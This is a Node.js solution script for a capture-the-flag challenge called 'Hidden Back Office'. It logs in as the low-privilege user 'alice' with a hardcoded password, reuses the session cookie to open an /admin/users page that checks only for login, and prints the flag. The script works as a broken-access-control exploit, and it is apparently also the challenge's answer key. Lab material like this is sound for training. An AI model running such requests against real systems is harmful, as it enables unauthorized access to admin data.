#!/usr/bin/env node
// Challenge 5 - Hidden Back Office: /admin/users only checks that the user is logged in.
// Usage: node solutions/05-hidden-back-office.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const res = await fetch(`${BASE}/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: 'alice', password: 'alice2026!', next: '/' }),
    redirect: 'manual',
  });
  if (res.status !== 302) throw new Error(`login failed with HTTP ${res.status}`);
  const cookie = res.headers.get('set-cookie').split(';')[0];

  const page = await (await fetch(`${BASE}/admin/users`, { headers: { Cookie: cookie } })).text();
  const flag = page.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found on /admin/users');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
